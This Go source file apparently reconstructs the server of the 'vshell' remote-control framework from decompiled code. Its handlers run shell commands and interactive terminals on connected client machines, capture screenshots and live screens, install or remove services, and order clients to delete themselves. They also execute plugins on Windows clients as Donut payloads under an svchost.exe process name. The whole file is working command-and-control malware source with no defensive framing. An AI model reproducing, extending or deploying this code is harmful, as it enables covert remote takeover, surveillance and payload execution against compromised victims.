package server

import (
	"bytes"
	"compress/gzip"
	"encoding/base64"
	"encoding/hex"
	"io"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"time"
)

// 本文件实现原版剩余 9 个 HTTP/WebSocket handler（依据 Kuna 反编译 0x1822d80/0x1822f40/
// 0x1830ae0/0x1830d80/0x1834e60/0x1835f20/0x1836bc0/0x1837680/0x1837d20 + 130 原版抓包实测）。
//
// 通用点：
//   - GcweaW 0x1820680 = 在 chan/file mux 会话上开流、发 JSON 信封、读一条响应；
//     ConnType 一般为 "v"（terminal/screen 用 "terminal"/"screen"）。
//   - 响应正文包装 ->|<内容>|<-；错误 ->|ERROR://<msg>|<-。
//   - JsonErr/JsonOkResult/JsonOkMessage 包络同 api.go。

func getClientByID(id int) *Client {
	if id == 0 {
		return nil
	}
	appStore.mu.RLock()
	defer appStore.mu.RUnlock()
	return appStore.Clients[id]
}

func stripLinkResult(raw string) string {
	s := strings.TrimPrefix(raw, "->|")
	s = strings.TrimSuffix(s, "|<-")
	return s
}

func isLinkError(raw string) bool {
	return strings.HasPrefix(raw, "->|ERROR://")
}

func stripLinkError(raw string) string {
	s := strings.TrimPrefix(raw, "->|ERROR://")
	s = strings.TrimSuffix(s, "|<-")
	return s
}

func writePlainClose(c *Ctx) {
	c.W.Header().Set("Content-Type", "text/plain; charset=utf-8")
	_, _ = c.W.Write([]byte("close"))
}

// ---- TerminalController.Shell（0x1837d20）----
// id + command；client 不存在或 !IsConnect → "client is close"；
// RPC Type "M" Z1=command；ERROR → JsonErr(去包装)，Windows 客户端做 GBK→UTF-8；
// 正常 → JsonOkResult(去包装结果，Windows 同样 GBK 转换)。
func handleTerminalShell(c *Ctx) error {
	id := c.Int("id")
	cmd := c.Str("command")
	cl := getClientByID(id)
	if cl == nil || !cl.IsConnect {
		c.Err("client is close")
		return nil
	}
	raw, err := gcweRPC(id, "v", "M", cmd, "", "", "", "")
	if err != nil {
		c.Err(err.Error())
		return nil
	}
	win := cl.OsName == "windows_amd64" || cl.OsName == "windows_386"
	if isLinkError(raw) {
		msg := stripLinkError(raw)
		if win {
			msg = decodeGBK([]byte(msg))
		}
		c.Err(msg)
		return nil
	}
	res := stripLinkResult(raw)
	if win {
		res = decodeGBK([]byte(res))
	}
	c.OK(res)
	return nil
}

// ---- ScreenshotController.Get（0x1836bc0）----
// 无 client 检查：直接 GcweaW(id,"v","S",quality) → 无会话 "connection error"。
// ERROR → JsonErr；去包装为空 → "ERROR, null data"；
// base64 StdEncoding 解码成功时把图片写入 <cwd>/screenshot/<id>/<unix>.png（MkdirAll 0766，WriteFile 0666，
// 失败忽略——原版在 /opt/vshell 缺写权限时也是静默失败）；返回原始 base64 字符串（JsonOkResult）。
func handleScreenshotGet(c *Ctx) error {
	// Kali 实测：Screenshot.Get 只读 query/form 参数（POST JSON 会被当作 id=0/quality="" → connection error）。
	id := c.QInt("id")
	quality := c.QStr("quality")
	raw, err := gcweRPC(id, "v", "S", quality, "", "", "", "")
	if err != nil {
		c.Err(err.Error())
		return nil
	}
	if isLinkError(raw) {
		c.Err(stripLinkError(raw))
		return nil
	}
	res := stripLinkResult(raw)
	if res == "" {
		c.Err("ERROR, null data")
		return nil
	}
	if decoded, derr := base64.StdEncoding.DecodeString(res); derr == nil {
		if appDir, gerr := os.Getwd(); gerr == nil {
			dir := filepath.Join(appDir, "screenshot", strconv.Itoa(id))
			if _, serr := os.Stat(dir); serr != nil {
				_ = os.MkdirAll(dir, 0766)
			}
			name := filepath.Join(dir, strconv.FormatInt(time.Now().Unix(), 10)+".png")
			_ = os.WriteFile(name, decoded, 0666)
		}
	}
	c.OK(res)
	return nil
}

// ---- InstallController.Install（0x1830ae0）/ Remove（0x1830d80）----
// id==0 → "id err"；name/description；RPC Type "VI"/"VR" Z1=name Z2=description；
// ERROR → JsonErr；否则 JsonOkResult(去包装结果)。
func handleInstallInstall(c *Ctx) error {
	return installLike(c, "VI")
}

func handleInstallRemove(c *Ctx) error {
	return installLike(c, "VR")
}

func installLike(c *Ctx, typ string) error {
	id := c.Int("id")
	if id == 0 {
		c.Err("id err")
		return nil
	}
	name := c.Str("name")
	desc := c.Str("description")
	raw, err := gcweRPC(id, "v", typ, name, desc, "", "", "")
	if err != nil {
		c.Err(err.Error())
		return nil
	}
	if isLinkError(raw) {
		c.Err(stripLinkError(raw))
		return nil
	}
	c.OK(stripLinkResult(raw))
	return nil
}

// ---- RunnerController.RunPlugin（0x1834e60）----
// vip 校验 → GetClient（缺失 "未找到客户端"）→ 读 plugins/<pluginName> → 扩展名/客户端类型校验 →
// 非 Windows：hex 原文，Z4="false"；Windows：Donut 载荷（.net 时 Z4="true"，Z2 固定进程名）；
// RPC Type "PluginRun" Z1=hex, Z2=进程名, Z3=procArg, Z4="true"/"false", Z5=""。
func handleRunnerRunPlugin(c *Ctx) error {
	if !appCfg.VIP {
		c.Err("Not VIP License")
		return nil
	}
	id := c.Int("id")
	cl := getClientByID(id)
	if cl == nil {
		c.Err("未找到客户端")
		return nil
	}
	pluginName := c.Str("pluginName")
	procArg := c.Str("procArg")
	data, err := os.ReadFile("plugins/" + pluginName)
	if err != nil {
		c.Err(normalizeOSError(err.Error()))
		return nil
	}
	// 原版检查的是 Client.Tp（不是 OsName）：Tp ∈ {dns,doh,dot,oss} 一律拒绝
	// （错误文案固定 "OSS and DNS only allow plugins smaller than 1MB"，即使文件小于 1MB）。
	switch cl.Tp {
	case "dns", "doh", "dot", "oss":
		c.Err("OSS and DNS only allow plugins smaller than 1MB")
		return nil
	}
	isWin := cl.OsName == "windows_amd64" || cl.OsName == "windows_386"
	var z1, z2, z4 string
	if isWin {
		if !hasSuffixFold(pluginName, ".exe") && !hasSuffixFold(pluginName, ".dll") && !hasSuffixFold(pluginName, ".net") {
			c.Err("windows support exe,net,dll extension")
			return nil
		}
		kind := pluginKind(pluginName) // exe / dll / net
		arch := "amd64"
		if cl.OsName == "windows_386" {
			arch = "i386"
		}
		payload, perr := buildPluginPayload(kind, arch, data)
		if perr != nil {
			c.Err(perr.Error())
			return nil
		}
		z1 = hex.EncodeToString(payload)
		z2 = `C:\Windows\System32\svchost.exe`
		if kind == "net" {
			z4 = "true"
		} else {
			z4 = "false"
		}
	} else {
		if hasSuffixFold(pluginName, ".exe") || hasSuffixFold(pluginName, ".dll") || hasSuffixFold(pluginName, ".net") {
			c.Err("support elf,so,dylib extension")
			return nil
		}
		z1 = hex.EncodeToString(data)
		z2 = pluginName
		z4 = "false"
	}
	raw, err := gcweRPC(id, "v", "PluginRun", z1, z2, procArg, z4, "")
	if err != nil {
		c.Err(err.Error())
		return nil
	}
	if isLinkError(raw) {
		c.Err(stripLinkError(raw))
		return nil
	}
	c.OK(stripLinkResult(raw))
	return nil
}

// ---- ClientController.DelFile（0x1822d80）----
// GetClient 缺失 → "client id not found"；RPC Type "DSELF"；ERROR → JsonErr；成功 → OkMessage("delete success")。
func handleClientDelFile(c *Ctx) error {
	id := c.Int("id")
	if getClientByID(id) == nil {
		c.Err("client id not found")
		return nil
	}
	raw, err := gcweRPC(id, "v", "DSELF", "", "", "", "", "")
	if err != nil {
		c.Err(err.Error())
		return nil
	}
	if isLinkError(raw) {
		c.Err(stripLinkError(raw))
		return nil
	}
	c.OKMessage("delete success")
	return nil
}

// ---- ClientController.DelProcess（0x1822f40）----
// 删除客户端记录 → 发 EXIT RPC（失败忽略）→ 清理该客户端隧道（Jhw3AG50z）→ 关闭管理器会话
// （B5in4l3.DelClient）→ 恒返回 OkMessage("delete success")（130 实测不存在 id 也成功）。
func handleClientDelProcess(c *Ctx) error {
	id := c.Int("id")
	// 1) 删除客户端记录
	appStore.mu.Lock()
	if _, ok := appStore.Clients[id]; ok {
		delete(appStore.Clients, id)
		_ = appStore.delClientRowLocked(id)
	}
	appStore.mu.Unlock()
	// 2) EXIT RPC（best-effort）
	_, _ = gcweRPC(id, "v", "EXIT", "", "", "", "", "")
	// 3) 清理关联隧道
	cleanupClientTunnels(id)
	// 4) 关闭该客户端的 mux 会话与监听器会话，清 p2p 会话表
	closeClientMux(id)
	closeClientMainSession(id)
	deleteAgentSession(id)
	c.OKMessage("delete success")
	return nil
}

func closeClientMux(id int) {
	if v, ok := clientMuxes.Load(id); ok {
		if s, ok2 := v.(*muxSession); ok2 {
			s.shutdown()
		}
	}
}

func closeClientMainSession(id int) {
	listenerRT.sessMu.Lock()
	if conn, ok := listenerRT.sessions[id]; ok && conn != nil {
		_ = conn.Close()
		delete(listenerRT.sessions, id)
	}
	listenerRT.sessMu.Unlock()
}

// cleanupClientTunnels 清掉 Client.Id==id 的隧道（对应原版 LSXidjbuCOe.Jhw3AG50z + BHZB6VrrE）。
func cleanupClientTunnels(id int) {
	appStore.mu.RLock()
	var ids []int
	for tid, t := range appStore.Tunnels {
		if t.Client != nil && t.Client.Id == id {
			ids = append(ids, tid)
		}
	}
	appStore.mu.RUnlock()
	for _, tid := range ids {
		tunnelDeleteOne(tid)
	}
}

// ---- TerminalController.Ws（0x1837680）----
// id → GetClient 缺失或 Status==false → JsonErr("client is close")；
// 开流发 terminal RPC（J3naZ4ZZ40U）；会话不存在 → 纯文本 "close"；
// Upgrade；WS↔流 双向转发（WS→流按原始字节；流→WS 用 TextMessage）；
// WS 关闭 → 向流写 "\nexit\n" 后关流；流结束 → 关 WS。
func handleTerminalWs(c *Ctx) error {
	id := c.Int("id")
	cl := getClientByID(id)
	if cl == nil || !cl.Status {
		c.Err("client is close")
		return nil
	}
	st, err := openRawLink(id, "terminal", "v", "terminal", "terminal")
	if err != nil {
		writePlainClose(c)
		return nil
	}
	ws, err := wsUpgrade(c.W, c.R)
	if err != nil {
		st.closeStream()
		return nil
	}
	// 浏览器 WebSocket 对 Text 帧做严格 UTF-8 校验：
	//   - 原版 Windows agent 输出 UTF-8 + ANSI 序列 → 原样透传；
	//   - 自研 agent 的管道 cmd（agent/internal/agent/pty_windows.go）输出是 OEM CP936(GBK)
	//     → termOutputDecoder 自动识别并转 UTF-8；WS→流方向检测到 GBK 模式时把 UTF-8 输入转回 GBK。
	winClient := cl.OsName == "windows_amd64" || cl.OsName == "windows_386"
	var decMu sync.Mutex
	var dec termOutputDecoder
	wsClosed := make(chan struct{})
	streamClosed := make(chan struct{})
	go func() {
		defer close(wsClosed)
		for {
			op, pl, rerr := ws.ReadMessage()
			if rerr != nil || op == wsOpClose {
				return
			}
			out := pl
			if winClient && op == wsOpText {
				decMu.Lock()
				gbkMode := dec.Mode() == 2
				decMu.Unlock()
				if gbkMode {
					out = encodeGBK(string(pl))
				}
			}
			if werr := st.writeRawStream(out); werr != nil {
				return
			}
		}
	}()
	go func() {
		defer close(streamClosed)
		for {
			chunk, rerr := st.readRawChunk()
			if rerr != nil {
				return
			}
			if winClient {
				decMu.Lock()
				s := dec.Decode(chunk)
				decMu.Unlock()
				if s != "" {
					if werr := ws.WriteMessage(wsOpText, []byte(s)); werr != nil {
						return
					}
				}
				continue
			}
			if werr := ws.WriteMessage(wsOpText, chunk); werr != nil {
				return
			}
		}
	}()
	select {
	case <-wsClosed:
		_ = st.writeRawStream([]byte("\nexit\n"))
		st.closeStream()
		_ = ws.WriteClose()
		_ = ws.Close()
	case <-streamClosed:
		st.closeStream()
		_ = ws.WriteClose()
		_ = ws.Close()
	}
	return nil
}

// ---- ScreenController.Ws（0x1835f20）----
// id + quality → GetClient 缺失 → JsonErr("未找到客户端")；
// OsName ∈ {dns,doh,dot,oss} → JsonErr("not support dns,doh,dot,oss")；
// 开流发 screen RPC（D1VgUA，Host=quality）；会话不存在 → 纯文本 "close"；
// Upgrade；流→WS 每块一个 BinaryMessage；WS→流原始字节；任一端结束即关两端（不写 exit）。
func handleScreenWs(c *Ctx) error {
	id := c.Int("id")
	quality := c.Str("quality")
	cl := getClientByID(id)
	if cl == nil {
		c.Err("未找到客户端")
		return nil
	}
	switch cl.Tp {
	case "dns", "doh", "dot", "oss":
		c.Err("not support dns,doh,dot,oss")
		return nil
	}
	st, err := openRawLink(id, "screen", quality, "screen", "screen")
	if err != nil {
		writePlainClose(c)
		return nil
	}
	ws, err := wsUpgrade(c.W, c.R)
	if err != nil {
		st.closeStream()
		return nil
	}
	wsClosed := make(chan struct{})
	streamClosed := make(chan struct{})
	var once sync.Once
	stopAll := func() {
		once.Do(func() {
			st.closeStream()
			_ = ws.Close()
		})
	}
	go func() {
		defer close(wsClosed)
		for {
			op, pl, rerr := ws.ReadMessage()
			if rerr != nil || op == wsOpClose {
				return
			}
			if werr := st.writeRawStream(pl); werr != nil {
				return
			}
		}
	}()
	go func() {
		defer close(streamClosed)
		// 屏幕流是连续拼接的 gzip member（每个 member = 一帧 JPEG）；前端对每条 WS 二进制消息
		// 单独做 pako.inflate，必须按 member 边界整帧发送，不能按 mux 4085 分块直转。
		r := &muxByteReader{st: st}
		var rec bytes.Buffer
		r.rec = &rec
		gz, gerr := gzip.NewReader(r)
		if gerr != nil {
			return
		}
		gz.Multistream(false)
		for {
			if _, rerr := io.Copy(io.Discard, gz); rerr != nil {
				return
			}
			if rec.Len() == 0 {
				return
			}
			msg := append([]byte(nil), rec.Bytes()...)
			rec.Reset()
			if werr := ws.WriteMessage(wsOpBinary, msg); werr != nil {
				return
			}
			if rerr := gz.Reset(r); rerr != nil {
				return
			}
			gz.Multistream(false) // Reset 会把 multistream 恢复默认 true，必须重新关闭逐 member 读取
		}
	}()
	select {
	case <-wsClosed:
		stopAll()
	case <-streamClosed:
		stopAll()
	}
	return nil
}

// muxByteReader 把 mux 原始流适配成 io.Reader+io.ByteReader，并把交出去的字节记录到 rec，
// 用于按 gzip member 边界截取完整帧。
type muxByteReader struct {
	st  *muxStream
	buf []byte
	rec *bytes.Buffer
}

func (m *muxByteReader) fill() error {
	for len(m.buf) == 0 {
		c, err := m.st.readRawChunk()
		if err != nil {
			return err
		}
		m.buf = c
	}
	return nil
}

func (m *muxByteReader) Read(p []byte) (int, error) {
	if err := m.fill(); err != nil {
		return 0, err
	}
	n := copy(p, m.buf)
	m.buf = m.buf[n:]
	if m.rec != nil {
		m.rec.Write(p[:n])
	}
	return n, nil
}

func (m *muxByteReader) ReadByte() (byte, error) {
	if err := m.fill(); err != nil {
		return 0, err
	}
	b := m.buf[0]
	m.buf = m.buf[1:]
	if m.rec != nil {
		m.rec.WriteByte(b)
	}
	return b, nil
}

func init() {
	register("ClientController", "Add", handleClientAdd)
	register("ClientController", "DelFile", handleClientDelFile)
	register("ClientController", "DelProcess", handleClientDelProcess)
	register("InstallController", "Install", handleInstallInstall)
	register("InstallController", "Remove", handleInstallRemove)
	register("RunnerController", "RunPlugin", handleRunnerRunPlugin)
	register("ScreenController", "Ws", handleScreenWs)
	register("ScreenshotController", "Get", handleScreenshotGet)
	register("TerminalController", "Shell", handleTerminalShell)
	register("TerminalController", "Ws", handleTerminalWs)
}

// normalizeOSError 把 Windows 的本地化系统错误文案归一成 Go/Linux 文案（仅影响错误字符串展示；
// 重建版实际部署在 Linux 时本来就输出后者）。
func normalizeOSError(msg string) string {
	msg = strings.ReplaceAll(msg, "\\", "/")
	msg = strings.ReplaceAll(msg, "The system cannot find the file specified.", "no such file or directory")
	msg = strings.ReplaceAll(msg, "The system cannot find the path specified.", "no such file or directory")
	msg = strings.ReplaceAll(msg, "Access is denied.", "permission denied")
	msg = strings.ReplaceAll(msg, "connectex: No connection could be made because the target machine actively refused it.", "connect: connection refused")
	msg = strings.ReplaceAll(msg, "connectex: A connection attempt failed because the connected party did not properly respond after a period of time, or established connection failed because connected host has failed to respond.", "connect: connection timed out")
	return msg
}
